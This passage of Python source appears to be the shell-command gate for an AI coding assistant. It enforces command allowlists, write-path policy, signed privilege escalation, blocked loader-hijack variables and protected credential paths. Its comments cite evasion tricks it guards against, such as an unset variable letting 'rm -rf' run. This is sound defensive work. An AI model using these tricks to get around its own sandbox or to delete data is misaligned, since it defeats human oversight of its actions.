                continue
        out.append(ch)
        i += 1
    return ''.join(out)


# ``$NAME``, ``${...}`` in any form, and the positional ``$1`` / ``$@`` / ``$*``.
# ``$$``, ``$?``, ``$#`` and ``$!`` are numbers and cannot move a path.
_LIVE_EXPANSION_RE = re.compile(
    r'\$(?:([A-Za-z_][A-Za-z0-9_]*)|\{([^}]*)\}|([0-9@*]))')


def _mark_unresolved_expansions(text: str) -> str:
    """Replace each expansion the shell would still perform in *text*.

    Run after ``_substitute_literal_vars``, so what is left has no value
    the write policy can know: a variable that is not provably literal, a
    ``${...}`` form, a positional parameter, a command substitution.  Each
    becomes UNRESOLVED_OPEN + name + UNRESOLVED_CLOSE (no name for a
    substitution), which holds no quote, space or operator, so the marked
    text tokenizes as the shell's words do.  The policy refuses a write
    target that starts with one.  Single-quoted and escaped text is copied:
    ``'$D'`` names a file called ``$D``.
    """
    if '$' not in text and '`' not in text:
        return text
    bodies = {s: e for s, e, _body, _kind in _find_substitution_spans(text)}
    out = []
    i, n = 0, len(text)
    in_sq = in_dq = False
    while i < n:
        ch = text[i]
        if in_sq:
            in_sq = ch != "'"
        elif i in bodies:
            out.append(UNRESOLVED_OPEN + UNRESOLVED_CLOSE)
            i = bodies[i]
            continue
        elif ch == '\\' and i + 1 < n:
            out.append(text[i:i + 2])
            i += 2
            continue
        elif ch == "'" and not in_dq:
            in_sq = True
        elif ch == '"':
            in_dq = not in_dq
        elif ch == '$':
            if text.startswith('$$', i):
                out.append('$$')
                i += 2
                continue
            m = _LIVE_EXPANSION_RE.match(text, i)
            if m:
                inner = re.match(r'[#!]?([A-Za-z_][A-Za-z0-9_]*)', m.group(2) or '')
                name = m.group(1) or m.group(3) or (inner.group(1) if inner else '{}')
                out.append(UNRESOLVED_OPEN + name + UNRESOLVED_CLOSE)
                i = m.end()
                continue
        out.append(ch)
        i += 1
    return ''.join(out)


def _var_uses_ok(segments: list, name: str, at: int, end: int | None = None,
                 defined_once: bool = True) -> bool:
    """Whether every use of *name* is a read of the value segment *at* gave it.

    *name* must not occur before segment *at*, and after it only as
    ``$NAME`` / ``${NAME}``.  With *defined_once* it occurs exactly once in
    segment *at* (a ``NAME=value`` statement); a ``for NAME in ...`` header
    passes False, since its words are data.  With *end*, it must not occur
    from segment *end* on.  ``at=-1`` asks that every occurrence be a read.
    """
    token = re.compile(r'(?<![A-Za-z0-9_])' + re.escape(name) + r'(?![A-Za-z0-9_])')
    for i, (_op, seg) in enumerate(segments):
        hits = list(token.finditer(seg))
        if i < at or (end is not None and i >= end):
            ok = not hits
        elif i == at:
            ok = len(hits) == 1 or not defined_once
        else:
            ok = all(seg[m.start() - 1:m.start()] == '$'
                     or (m.start() >= 2 and seg[m.start() - 2:m.start()] == '${'
                         and seg[m.end():m.end() + 1] == '}')
                     for m in hits)
        if not ok:
            return False
    return True


# Variables the shell sets or the executor changes for the child; their
# value in this process is not what a command reads.
_SHELL_MANAGED_VARS = frozenset({
    'PWD', 'OLDPWD', 'SHLVL', '_', 'IFS', 'OPTIND', 'OPTARG', 'PPID',
    'RANDOM', 'LINENO', 'SECONDS', 'PATH', 'CDPATH',
})
# A ``for`` word that is one word wherever it is substituted; glob
# characters are kept and judged as a glob written in place would be.
_LOOP_WORD_RE = re.compile(r'[A-Za-z0-9_@%+:,./*?\[\]-]+')
_LOOP_STARTERS = frozenset({'for', 'while', 'until', 'select'})


def _subst_context(segment: str, start: int, spans: list) -> tuple:
    """Classify where the substitution starting at *start* sits in *segment*.

    Returns ``(in_double_quotes, in_assignment)``.  ``in_assignment`` is
    true when the token lies in the value of a leading ``NAME=value`` word
    (``LB=$(...)``, ``A=1 LB=pre$(...)``).  Earlier substitution spans are
    masked out before scanning so quotes inside their bodies (which the
    span finder tracked separately) cannot skew the outer quote state.
    """
    masked = list(segment)
    for s, e, _body, _kind in spans:
        if e <= start:
            masked[s:e] = 'x' * (e - s)
    masked = ''.join(masked)

    in_sq = in_dq = False
    i = 0
    while i < start:
        ch = masked[i]
        if ch == '\\' and not in_sq:
            i += 2
            continue
        if ch == "'" and not in_dq:
            in_sq = not in_sq
        elif ch == '"' and not in_sq:
            in_dq = not in_dq
        i += 1

    in_assign = False
    pos = len(masked) - len(masked.lstrip())
    while pos < len(masked):
        word = _consume_raw_word(masked[pos:])
        if not word or not _ENV_ASSIGN_RE.match(word):
            break
        if pos <= start < pos + len(word):
            in_assign = True
            break
        pos += len(word)
        pos += len(masked[pos:]) - len(masked[pos:].lstrip())
    return in_dq, in_assign


def _quote_subst_output(output: str, in_dq: bool, in_assign: bool) -> str:
    """Re-quote a substitution's stdout for splicing back into the segment.

    The resolved segment is re-tokenized by ``shlex``, re-scanned for
    redirections and peeled for ``NAME=value`` prefixes, so raw output
    containing whitespace, quotes or ``>`` was re-parsed as shell syntax.
    Bash never does that: an assignment RHS and a ``"$(...)"`` are one
    word regardless of content.  Those two contexts get the output in
    single quotes (``'`` itself as ``'\\''``); inside double quotes the
    enclosing quote is closed first and reopened after, which the
    tokenizer concatenates into one word.  An unquoted argument position
    is left as-is: there bash does word-split, and splicing the raw text
    already approximates that.
    """
    if not (in_dq or in_assign):
        return output
    quoted = "'" + output.replace("'", "'\\''") + "'"
    if in_dq:
        return '"' + quoted + '"'
    return quoted


def _extract_command_substitutions(command: str) -> list:
    """Return the *outermost* command substitutions found in *command*.

    Recognizes both ``$( ... )`` and backtick ``` ... ``` forms and is
    quote- and nesting-aware, replacing three duplicated, broken call
    sites that used ``re.findall(r'\\$\\(([^)]+)\\)', ...)`` plus ad-hoc
    ``re.sub``/``.replace`` masking.  Those had three defects this fixes:

      1. ``[^)]+`` stopped at the first ``)``, truncating a genuine
         substitution whose body contained a ``)`` inside a quoted string
         (e.g. ``echo "$(grep ')' file)"``) and leaving the tail
         unvalidated.
      2. They masked single-quoted regions with a separate ``re.sub`` —
         correct, but duplicated and easy to drift.
      3. The main path stripped *all* backticks before the backtick
         ``findall``, so backtick substitutions were never validated at
         all (a real enforcement gap, not just a false positive).

    Parsing rules (bash semantics):
      - inside single quotes nothing is a substitution;
      - ``$( )`` nesting is balanced by depth, ignoring ``)`` that appears
        inside quotes within the substitution body;
      - backticks do not nest; a backtick is literal inside single quotes;
      - backslash escapes the next char except inside single quotes.

    Only outermost substitutions are returned.  Nested substitutions are
    revalidated naturally because each returned string is passed back
    through ``is_command_allowed``.  Empty/whitespace-only captures are
    dropped so callers don't recurse into a nonsense "Empty command".
    """
    return [body for _start, _end, body, _kind in _find_substitution_spans(command)
            if body.strip()]


# Import centralized shell configuration
# Go up two levels: shell_server.py -> mcp_servers/ -> app/ -> site-packages (or project root)
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))
from app.config.shell_config import get_default_shell_config
from app.config.write_policy import WritePolicyManager
from app.utils.process_utils import resolve_executable
from app.utils.logging_utils import logger
from app.config.scope_canonical import (
    is_env_scope_authorized, strip_escalations,
    SIG_ENV_KEY, SESSION_GRANT_ENV_KEY, SESSION_NONCE_ENV_KEY,
    anchor_block_reason, approve_command,
)
# Heredoc detection + body-stripping live in write_policy as the single source
# of truth.  shell_server previously kept a twin _HEREDOC_RE that had to be
# hand-synced ("kept in lockstep"); importing the shared helper removes that
# drift hazard.  Routing (_execute_pipeline → sh -c) and validation
# (is_command_allowed) now both consult the same opener definition.
from app.mcp_servers.write_policy import (
    ShellWriteChecker, _strip_heredoc_bodies, _has_heredoc,
    _heredoc_body_commands, _strip_redirections, _strip_shell_comments,
    UNRESOLVED_OPEN, UNRESOLVED_CLOSE,
)


class ShellServer:
    """MCP server that provides shell command execution tools."""
    
    def __init__(self, env: Optional[dict] = None):
        # ``env`` is the environment whose privilege state this instance
        # adjudicates.  The MCP subprocess passes nothing and reads its own
        # os.environ, as before.  The job runner (app/jobs/policy.py)
        # constructs an in-process instance over the exact env the manager
        # would give the shell subprocess, so a job gets the same verdict —
        # same allowlist, same grants, same gate — as the shell tool.  It is
        # consulted only for the escalation gate and the privilege reads
        # below; non-privilege knobs (timeouts, output caps) stay on the
        # process environment.
        _env = os.environ if env is None else env
        # What ``$NAME`` reads when the command does not set NAME: the live
        # process environment for the shell server, the job's environment
        # when a job is being adjudicated.
        self._expansion_env = _env
        self.request_id = 0

        # ── Concurrent request dispatch ───────────────────────────────────
        # Responses are written by several tasks at once. print() emits the
        # payload and the trailing newline as two separate writes, so
        # concurrent writers can interleave mid-record and corrupt the
        # JSON-RPC framing. Serialize every response behind this lock.
        self._stdout_lock = asyncio.Lock()
        # Bound in-flight commands. Each running command occupies a thread
        # from asyncio's shared default ThreadPoolExecutor (and forks a
        # subprocess), so unbounded dispatch would both fork without limit
        # and silently re-serialize once the pool saturates. The stdin
        # reader permanently occupies one pool thread, so keep this below
        # the pool size (min(32, cpu_count + 4)).
        try:
            _max_inflight = int(os.environ.get("ZIYA_SHELL_MAX_CONCURRENT", "8"))
        except (TypeError, ValueError):
            _max_inflight = 8
        self._dispatch_semaphore = asyncio.Semaphore(max(1, _max_inflight))

        # ── Escalation-config integrity gate (ASR F-004 / F-007) ──────────────
        # Every privilege-bearing value this server trusts (ALLOW_COMMANDS, the
        # write-policy fields, SAFE_GIT_OPERATIONS, YOLO_MODE) arrives via the
        # process environment.  Before trusting ANY of it, verify that any
        # escalation BEYOND the built-in floor carries a valid root-minted
        # Ed25519 signature (ZIYA_SCOPE_SIG).  If it does not, clamp the env back
        # to the floor so unsigned escalations simply do not take effect.  An
        # empty delta (config at/within the floor, incl. narrowing) needs no
        # signature and passes through unchanged — keeping the shell-config /
        # write-policy GUIs live for everyday edits.  All later reads in this
        # __init__ use self._scope_env, never os.environ directly.
        if is_env_scope_authorized(_env):
            self._scope_env = dict(_env)
            self._scope_clamp_notice = None
        else:
            print(
                "🔒 SCOPE_GATE: unsigned/invalid escalation in environment — "
                "falling back to default policy floor",
                file=sys.stderr,
            )
            self._scope_env = strip_escalations(_env)
            # Capture WHY for the humans downstream. The clamp itself is the
            # right security behavior, but a one-line stderr warning is
            # invisible from the chat/tool surface — a user who has just
            # "approved" an escalation sees only generic BLOCKED errors with
            # no hint that their config was silently discarded (2026-08-22
            # ffmpeg incident). The notice is appended to policy-block
            # messages below so the failure explains itself where it is felt.
            _sig = bool(_env.get(SIG_ENV_KEY))
            _grant = bool(_env.get(SESSION_GRANT_ENV_KEY))
            _nonce = bool(_env.get(SESSION_NONCE_ENV_KEY))
            if _grant and not _nonce:
                _why = ("a session grant was supplied without a session nonce; "
                        "the spawning server is likely running stale code that "
                        "cannot forward grants — restart the Ziya server")
            elif _grant:
                _why = ("the session grant did not verify for this session "
                        "(stale grant from a previous server start, or minted "
                        f"for another server); redo `{approve_command('--session')}`")
            elif _sig:
                _why = ("ZIYA_SCOPE_SIG did not match the escalation delta "
                        f"(config changed after signing); re-run `{approve_command()}`")
            else:
                _why = "no signature or session grant accompanied the escalated values"
            # Windows: a signature that is itself fine is still refused when
            # the elevation gate it depends on is not intact.  Say that, not
            # "did not match", or the user re-signs forever.
            _gate = anchor_block_reason() if (_sig or _grant) else ""
            if _gate:
                _why = f"approvals are not honored on this machine: {_gate}"
            self._scope_clamp_notice = (
                "Escalated shell config was present at startup but FAILED "
                f"verification and was clamped to the built-in floor: {_why}"
            )

        # Yolo mode — bypass command allowlist (except always_blocked)
        self.yolo_mode = self._scope_env.get('YOLO_MODE', 'false').lower() in ('true', '1', 'yes')

        # This process never runs the full plugin initialize(), so register the
        # enterprise shell-config providers here.  Without it their additions
        # reached the parent's view of the allowlist but not this enforcer.
        # They come from installed code, not from env values, so they sit
        # outside the signed scope checked above.
        try:
            from app.plugins import initialize_shell_config_providers
            initialize_shell_config_providers()
        except Exception as _e:  # noqa: BLE001 - never block startup
            print(f"shell config provider init failed: {_e}", file=sys.stderr)

        # Use centralized configuration (merged with plugin provider additions)
        self._effective_config = get_default_shell_config()
        self.allowed_commands = self._effective_config["allowedCommands"].copy()

        # Credential paths a curl @file upload must not read: the built-in
        # set plus any a shell-config provider adds (an SSO cookie dir, ...).
        self._sensitive_fragments = self._BASE_SENSITIVE_FRAGMENTS
        try:
            from app.plugins import get_shell_config_additions
            _extra = get_shell_config_additions().get("additional_sensitive_paths", [])
            self._sensitive_fragments += tuple(str(f).lower() for f in _extra if f)
        except Exception as _e:  # noqa: BLE001 - keep the built-in set
            print(f"shell config sensitive paths unavailable: {_e}", file=sys.stderr)

        # Write policy
        self.wp_manager = WritePolicyManager()
        self.wp_manager.merge_env_overrides(self._scope_env)
        self.write_checker = ShellWriteChecker(self.wp_manager)
        # Let the write policy see inside ``$(...)``/backtick bodies with the
        # same finder the allowlist validator uses.
        self.write_checker.subst_fn = _extract_command_substitutions
        # Let it judge ``D=/x/y; mkdir -p $D`` by the path ``$D`` names.
        self.write_checker.vars_fn = self._write_target_vars
        self.write_checker.expand_fn = _substitute_literal_vars
        self.write_checker.mark_fn = _mark_unresolved_expansions

        # Get configuration from environment
        # Read via _scope_env, per the invariant stated above. This var is
        # deliberately NOT in ESCALATION_ENV_KEYS (scope_canonical) and so is
        # never rewritten by strip_escalations: like ALWAYS_BLOCKED_COMMANDS it
        # cannot carry an escalation — the default is 'true', so setting it can
        # only no-op or restrict. The escalation-bearing half of git is
        # SAFE_GIT_OPERATIONS, which IS gated and IS read from _scope_env
        # below. Routed through _scope_env anyway so this module has exactly
        # one privilege-read path and its stated invariant is literally true.
        self.git_operations_enabled = self._scope_env.get('GIT_OPERATIONS_ENABLED', 'true').lower() in ('true', '1', 'yes')
        self.command_timeout = int(os.environ.get('COMMAND_TIMEOUT', '30'))  # Increased from 10 to 30 seconds
        
        # Hard ceiling for model-requested timeouts (matches TOOL_EXEC_TIMEOUT in streaming_tool_executor)
        self.max_timeout = int(os.environ.get('MAX_COMMAND_TIMEOUT', '300'))

        # Hard ceiling on captured command output returned to the caller.
        # communicate() buffers a child's entire stdout/stderr in memory, and
        # that text is then handed to the model context — a command emitting
        # hundreds of MB (a runaway `cat`/`find`, a huge log) would bloat both.
        # Bound the *returned* output (head+tail kept) with an explicit marker.
        self.max_output_bytes = int(os.environ.get('ZIYA_MAX_SHELL_OUTPUT_BYTES', str(512 * 1024)))
        
        # Default pattern for commands: command name followed by optional arguments
        self.default_command_pattern = r"^{cmd}(\s+.*)?$"
        
        # Command pattern overrides for commands that need special handling
        self.command_pattern_overrides = {
            # Add any special pattern overrides here if needed
        }
        
        # Get additional allowed commands from environment (legacy support)
        env_commands = self._scope_env.get('ALLOW_COMMANDS', '').split(',')
        env_commands = [cmd.strip() for cmd in env_commands if cmd.strip()]
        
        # Add environment commands to allowed commands list
        for cmd in env_commands:
            if cmd and cmd not in self.allowed_commands:
                self.allowed_commands.append(cmd)

        # Commands the human granted explicitly, as opposed to the ones the
        # built-in defaults or an enterprise plugin admit.  _scope_env has
        # already been verified or clamped to the floor above, so an entry
        # here beyond the floor carries a ziya-approve signature; a value
        # hand-written into mcp_config.json never reaches this set.  The
        # hard-coded subcommand hardening (_aws_subcommand_blocked) defers to
        # these: a user who put "aws" in their Shell Configuration allowlist
        # asked for aws, not for "aws minus whatever this file finds risky".
        self.explicit_commands = set(env_commands)

        # Add destructive commands (rm, mv, cp, mkdir, etc.) to the allowlist
        # so they pass the command-name gate.  The write policy checker
        # (ShellWriteChecker._destructive) validates their *target paths*
        # against safe_write_paths / allowed_write_patterns, so these are
        # only permitted when operating on declared-safe areas.
        for cmd in self.wp_manager.policy.get('destructive_commands', []):
            if cmd not in self.allowed_commands:
                self.allowed_commands.append(cmd)

        # Add interpreters to command allowlist
        for interp in self.wp_manager.policy.get('allowed_interpreters', []):
            if interp not in self.allowed_commands:
                self.allowed_commands.append(interp)

        # Build safe command patterns dynamically from allowed commands
        self.safe_command_patterns = self._build_safe_command_patterns()

        # Add git operations if enabled
        if self.git_operations_enabled:
            # The floor is the config's list -- the same source scope_canonical
            # derives its floor from -- not a second hand-maintained literal.
            # An explicit (verified) SAFE_GIT_OPERATIONS still narrows or
            # widens it; only its absence lands here.
            _git_ops_raw = self._scope_env.get('SAFE_GIT_OPERATIONS')
            if _git_ops_raw is None:
                safe_git_ops = list(self._effective_config.get('safeGitOperations', []))
            else:
                safe_git_ops = _git_ops_raw.split(',')
            safe_git_ops = [op.strip() for op in safe_git_ops if op.strip()]
            
            self.git_patterns = {
                'status': r'^git\s+status(\s+.*)?$',
                'log': r'^git\s+log(\s+.*)?$',
                'show': r'^git\s+show(\s+.*)?$',
                'diff': r'^git\s+diff(\s+.*)?$',
                # git grep is read-only EXCEPT for -O/--open-files-in-pager, which
                # executes an arbitrary pager command on the matching files, so that
                # form is refused. The short-option class is matched case-insensitively
                # upstream, which also costs the short -o form; --only-matching works.
                'grep': r'^git\s+grep(?=\s|$)(?!.*--open-files-in-pager)(?!.*\s-[A-Za-z]*O)(\s+.*)?$',
                'branch': r'^git\s+branch(\s+(?!-[dD]|--delete).*)?$',  # Allow branch listing, not deletion
                'remote': r'^git\s+remote(\s+(?!rm|remove).*)?$',  # Allow remote listing, not removal
                'config --get': r'^git\s+config\s+--get(\s+.*)?$',  # Only allow getting config, not setting
                'ls-files': r'^git\s+ls-files(\s+.*)?$',
                'ls-tree': r'^git\s+ls-tree(\s+.*)?$',
                'blame': r'^git\s+blame(\s+.*)?$',
                'cat-file': r'^git\s+cat-file(\s+.*)?$',
                'check-ignore': r'^git\s+check-ignore(\s+.*)?$',
                'tag': GIT_TAG_READ_ONLY_PATTERN,  # listing/verification only; see module constant
                'stash list': r'^git\s+stash\s+list(\s+.*)?$',
                'reflog': r'^git\s+reflog(\s+.*)?$',
                'rev-parse': r'^git\s+rev-parse(\s+.*)?$',
                'rev-list': r'^git\s+rev-list(\s+.*)?$',
                'describe': r'^git\s+describe(\s+.*)?$',
                'shortlog': r'^git\s+shortlog(\s+.*)?$',
                'whatchanged': r'^git\s+whatchanged(\s+.*)?$',
            }
            # Every read-only pattern refuses --output=<file>; applied here so
            # an op added to the table above inherits it (see
            # _GIT_NO_OUTPUT_FILE).
            self.git_patterns = {
                op: _refuse_output_file(p) for op, p in self.git_patterns.items()
            }
            
            # Only add enabled git operations
            for op in safe_git_ops:
                if op in self.git_patterns:
                    self.safe_command_patterns[f'git_{op.replace(" ", "_").replace("-", "_")}'] = self.git_patterns[op]
                    # Also add to allowed commands list for display purposes
                    if op not in self.allowed_commands and f'git {op}' not in self.allowed_commands:
                        self.allowed_commands.append(f'git {op}')

        # Allowed commands this Windows host has no program for.  They stay
        # allowed (a later install works after a restart) but are left out of
        # the description the model reads, so it does not spend calls on
        # ``lsof: command not found``.  Without Git for Windows nearly
        # everything is missing and _windows_note says so instead.
        self._unavailable = (
            _missing_commands(self.allowed_commands)
            if _IS_WINDOWS and _git_usr_bin() else frozenset())

        # Start-up and per-verdict narration is DEBUG, through the logging
        # system: this class is also built in-process (app/jobs/policy.py,
        # app/shadow/policy.py), where a bare print lands on a terminal.
        logger.debug("Shell server starting with %d allowed command patterns", len(self.safe_command_patterns))
        available_commands = ', '.join(sorted(set([p.split('_')[0] if '_' in p else p for p in self.safe_command_patterns.keys()])))
        logger.debug("Available commands: %s", available_commands)
        logger.debug("YOLO mode: %s", self.yolo_mode)
        logger.debug("Git operations enabled: %s", self.git_operations_enabled)
        logger.debug("Safe write paths: %s", self.wp_manager.policy.get('safe_write_paths', []))
        logger.debug("Write patterns: %s", self.wp_manager.policy.get('allowed_write_patterns', []))
        logger.debug("Interpreters: %s", self.wp_manager.policy.get('allowed_interpreters', []))
        if _IS_WINDOWS:
            logger.debug("Git for Windows tools: %s", _git_usr_bin() or 'not found')
            if self._unavailable:
                logger.debug("Allowed but not installed (left out of the tool description): %s",
                             ', '.join(sorted(self._unavailable)))
        
    def _timeout_bounds(self, task_scope: Any) -> tuple:
        """Return ``(default, ceiling)`` seconds for one shell call.

        A task-scope ``shell_timeout_secs`` grant raises BOTH, not just
        the ceiling: a card that declared it needs 20 minutes for
        `npm run build` should not additionally have to remember to
        pass ``timeout`` on every invocation for the grant to bite —
        that requirement is exactly what made the grant unreliable in
        practice.

        Only ever raises.  A malformed or non-positive grant is
        ignored rather than allowed to shorten the base ceiling.
        """
        granted = None
        if isinstance(task_scope, dict):
            try:
                raw = task_scope.get("shell_timeout_secs")
                granted = int(raw) if raw else None
            except (TypeError, ValueError):
                granted = None
            if granted is not None and granted <= 0:
                granted = None
        ceiling = max(self.max_timeout, granted or 0)
        default = granted or self.command_timeout
        return default, ceiling

    @staticmethod
    def _expandvars_with(text: str, mapping: dict) -> str:
        """Expand $VAR / ${VAR} using the given mapping instead of os.environ.

        Mirrors os.path.expandvars' quote-naive behavior (it expands inside
        quotes too) so callers get consistent semantics whether or not
        pipeline-local variables are in play.  Unknown names are left
        untouched, matching the stdlib expander.
        """
        def _repl(m: 're.Match') -> str:
            name = m.group(1) or m.group(2)
            return mapping.get(name, m.group(0))
        return re.sub(r'\$(\w+)|\$\{(\w+)\}', _repl, text)

    def _expand_and_tokenize(self, cmd_segment: str, extra_env: dict | None = None,
                             cwd: str | None = None) -> list:
        """Expand shell features in Python and tokenize into an args list.

        Handles environment variables, tilde expansion, and glob patterns
        so that subprocess can be called with shell=False.

        ``cwd`` is the directory the segment will run in.  Relative glob
        patterns are resolved against it, not against the server process's
        own cwd, so ``cd pkg && cp src/*.ts out/`` globs inside ``pkg``.
        Matches stay relative because the subprocess runs with that cwd.
        """
        # Expand environment variables ($VAR, ${VAR}) before tokenizing.
        # When pipeline-local shell variables are supplied, expand against a
        # merged view (os.environ overlaid with them) so assignments earlier
        # in the same command are visible; otherwise defer to the stdlib
        # expander to preserve its exact semantics.
        # An escaped ``\$`` / ``\``` must survive expansion AND tokenizing as
        # the bare character; see _protect_escaped_expansions.
        cmd_segment = _protect_escaped_expansions(cmd_segment)
        expanded = self._expand_vars(cmd_segment, extra_env)

        try:
            tokens = shlex.split(expanded)
        except ValueError as e:
            # Malformed quoting — fall back to naive whitespace split
            logger.debug("shlex.split failed (%s), falling back to split()", e)
            tokens = expanded.split()
        tokens = [_restore_escaped_expansions(t) for t in tokens]

        if not tokens:
            return tokens

        # Which words carried an UNQUOTED glob metacharacter.  Derived from
        # the raw (pre-shlex) text because quoting is still visible there;
        # `tokens` has already lost it.  Alignment is by index: both split
        # on the same whitespace boundaries, so word i is token i.  If the
        # counts disagree -- reachable only via the malformed-quote fallback
        # above, which splits differently -- the per-word verdict is dropped
        # rather than misapplied to the wrong argument, leaving the older
        # quote-blind behaviour in place.
        raw_words = _split_raw_words(expanded)
        globbable = None
        if len(raw_words) == len(tokens):
            globbable = [_has_unquoted_glob(w) for w in raw_words]

        # Apply tilde expansion and glob expansion per-token (after splitting)
        tokens = [os.path.expanduser(t) for t in tokens]
        result = [tokens[0]]
        for i, arg in enumerate(tokens[1:], start=1):
            should_glob = (
                any(ch in arg for ch in _GLOB_METACHARS) if globbable is None
                else globbable[i]
            )
            if should_glob:
                matches = glob.glob(arg, root_dir=cwd)
                if matches:
                    result.extend(sorted(matches))
                else:
                    # No matches — pass the literal pattern (matches bash behavior)
                    result.append(arg)
            else:
                result.append(arg)

        return result

    def _expand_vars(self, cmd_segment: str, extra_env: dict | None = None) -> str:
        """Expand ``$VAR``/``${VAR}`` without touching quotes or word breaks.

        Shared by the tokenizer and the redirection scanner so both see the
        same text.  If they expanded differently, a fused redirect with a
        variable target (``cmd >$OUT``) would be an operator to one and
        data to the other.
        """
        if extra_env:
            return self._expandvars_with(cmd_segment, {**os.environ, **extra_env})
        return os.path.expandvars(cmd_segment)

    @staticmethod
    def _peel_env_prefix(cmd_segment: str) -> tuple:
        """Strip leading ``NAME=value`` env assignments from a command segment.

        Returns ``(cleaned_segment, env_dict, denial_reason)``.  If any
        peeled name is in ``_BLOCKED_ENV_PREFIXES`` the denial_reason is
        populated and the caller should reject the command.  ``env_dict``
        contains the accepted assignments so the executor can pass them
        to subprocess.
        """
        env: dict = {}
        remaining = cmd_segment.lstrip()
        while True:
            m = _ENV_ASSIGN_RE.match(remaining)
            if not m:
                break
            name = m.group(1)
            if name in _BLOCKED_ENV_PREFIXES:
                return remaining, {}, (
                    f"environment variable '{name}' cannot be set as a "
                    f"command prefix (blocked dynamic-loader hijack vector)"
                )
            # Tokenize just enough to consume one VAR=value pair (handles
            # quoted values).  shlex doesn't understand $(...) grouping,
            # so if the value starts with $( we manually find the matching
            # closing paren before falling back to shlex.
            eq_pos = remaining.index('=')
            after_eq = remaining[eq_pos + 1:]
            if after_eq.startswith('$(') or after_eq.startswith('"$('):
                tok = _consume_assignment_with_subst(remaining)
                if tok is not None:
                    env[name] = tok.split('=', 1)[1]
                    remaining = remaining[len(tok):].lstrip()
                    continue
            # Consume one raw ``NAME=value`` word, quotes included, so the
            # slice below advances past the *exact* source span.  Using
            # shlex to find the boundary was wrong: shlex(posix=True) strips
            # the surrounding quotes, so ``len(tok)`` was shorter than the
            # raw span and the leftover quote/tail (e.g. the trailing ``1"``
            # of ``ALL="150 … 141"``) was re-validated as a bogus command,
            # producing ``'1"' is not allowed``.  We still run shlex on the
            # raw word to compute the *unquoted* value for the env dict.
            raw_tok = _consume_raw_word(remaining)
            try:
                unquoted = shlex.split(raw_tok, posix=True)[0]
            except (ValueError, IndexError):
                # Unbalanced quotes — let downstream handling deal with it
                break
            value = unquoted.split('=', 1)[1]
            env[name] = value
            # Drop the raw token (incl. its trailing whitespace) from
            # the remaining string.
            remaining = remaining[len(raw_tok):].lstrip()
        return remaining, env, ""

    def _model_writable(self, path: str) -> bool:
        """Whether the write policy lets a shell command write *path*."""
        try:
            return bool(self.write_checker._is_write_allowed(path))
        except Exception:
            return True

    def _literal_command_vars(self, command: str, paths: bool = False) -> dict:
        """Variables whose value is a known literal word wherever they are read.

        ``P=/opt/x/python3; for s in a b; do $P $s.py; done`` was refused
        with ``'$P' is not allowed``: the command word held an expansion, so
        nothing could be matched.  The value can be known statically, but
        only when no other reading of the command gives ``$P`` a different
        value -- or none: an unset ``$P`` expands to nothing and the NEXT
        word runs (``false && P=ls; $P rm -rf x`` runs ``rm``).  A name
        qualifies when all of these hold:

        * it is assigned once, as a bare ``NAME=value`` segment (no command
          after it) joined by ``;`` or a newline, not ``&&`` / ``||``, and
          not a member of a pipeline;
        * that segment comes before any compound keyword, ``(``, ``)``,
          ``{`` or ``}``, so it is not inside a branch, loop, function or
          subshell;
        * the value is a single literal word (_LITERAL_VAR_VALUE_RE);
        * the name does not occur before the assignment, and every later
          occurrence is ``$NAME`` or ``${NAME}`` (``read P``, ``for P in``,
          ``P+=x``, ``${P:-x}`` all disqualify it);
        * the command uses nothing that can write a variable under a
          computed name (_VAR_WRITER_RE, _BRACE_ASSIGN_RE).

        Both execution routes then agree with the value: ``sh -c`` by shell
        semantics, and the shell=False orchestrator because it records a
        bare assignment in ``shell_vars`` and expands ``$P`` from it.

        A value may read an earlier literal (``B=/x; D=$B/deep``): it is
        the word that expands to, and it qualifies only while every name
        it reads does.

        With *paths* (the write policy's use, where the value is a write
        target rather than a command word) a value of ``~`` or ``~/...``
        is accepted as the home path, when the tilde is unquoted (a shell
        leaves a quoted one alone) and the command does not assign HOME.
        """
        if '$' not in command or _BRACE_ASSIGN_RE.search(command):
            return {}
        text = _strip_shell_comments(_strip_heredoc_bodies(command))
        if _VAR_WRITER_RE.search(text):
            return {}
        segments = self._split_by_shell_operators(text)
        tilde_ok = paths and not re.search(r'(?<![A-Za-z0-9_])HOME\+?=', text)
        found: dict = {}
        known: dict = {}
        for i, (op, seg) in enumerate(segments):
            # Read earlier literals through, so ``D=$B/deep`` is judged as
            # the word it expands to.  ``deps`` may over-count; it is only
            # used to drop this name if one of them is dropped.
            resolved = _substitute_literal_vars(seg, known)
            deps = set()
            if resolved != seg:
                deps = {n for n in known if re.search(
                    r'(?<![A-Za-z0-9_])' + re.escape(n) + r'(?![A-Za-z0-9_])', seg)}
                seg = resolved
            if seg.split()[0] in _SHELL_KEYWORDS or _has_unquoted_char(seg, '(){}'):
                break
            if op not in ('', ';'):
                continue
            if i + 1 < len(segments) and segments[i + 1][0] == '|':
                continue
            rest, env, reason = self._peel_env_prefix(seg)
            if reason or rest.strip():
                continue
            for name, value in env.items():
                if name in found:
                    continue
                if tilde_ok and (value == '~' or value.startswith('~/')):
                    if not any(w == name + '=~' or w.startswith(name + '=~/')
                               for w in _split_raw_words(seg)):
                        continue
                    value = os.path.expanduser(value)
                if _LITERAL_VAR_VALUE_RE.fullmatch(value):
                    found[name] = (value, i, deps)
                    known[name] = value

        out: dict = {}
        for name, (value, at, deps) in found.items():
            if _var_uses_ok(segments, name, at) and all(dep in out for dep in deps):
                out[name] = value
        return out

    def _write_target_vars(self, command: str) -> dict:
        """What the write policy reads each ``$NAME`` as: name -> values.

        Three sources, each only where the value is certain at every read:

        * a literal the command assigns (_literal_command_vars): one value;
        * the variable of the command's only loop, ``for NAME in WORDS``
          with literal words, read inside the loop body: every word.  After
          ``done`` it is not resolved (a loop in a pipeline runs in a
          subshell and leaves it unset);
        * an environment variable the command never sets, whose value is
          one literal word (``$HOME``): that value.

        Anything else is left for ``_mark_unresolved_expansions``.
        """
        out = {name: [value] for name, value
               in self._literal_command_vars(command, paths=True).items()}
        if '$' not in command or _BRACE_ASSIGN_RE.search(command):
            return out
        text = _strip_shell_comments(_strip_heredoc_bodies(command))
        if _VAR_WRITER_RE.search(text):
            return out
        segments = self._split_by_shell_operators(text)
        home_ok = not re.search(r'(?<![A-Za-z0-9_])HOME\+?=', text)

        heads, dones = [], []
        for i, (_op, seg) in enumerate(segments):
            words = seg.split()
            if words[:1] == ['done']:
                dones.append(i)
            while words and words[0] in ('do', 'then', 'else', '{', '!'):
                words = words[1:]
            if words and words[0] in _LOOP_STARTERS:
                heads.append(i)
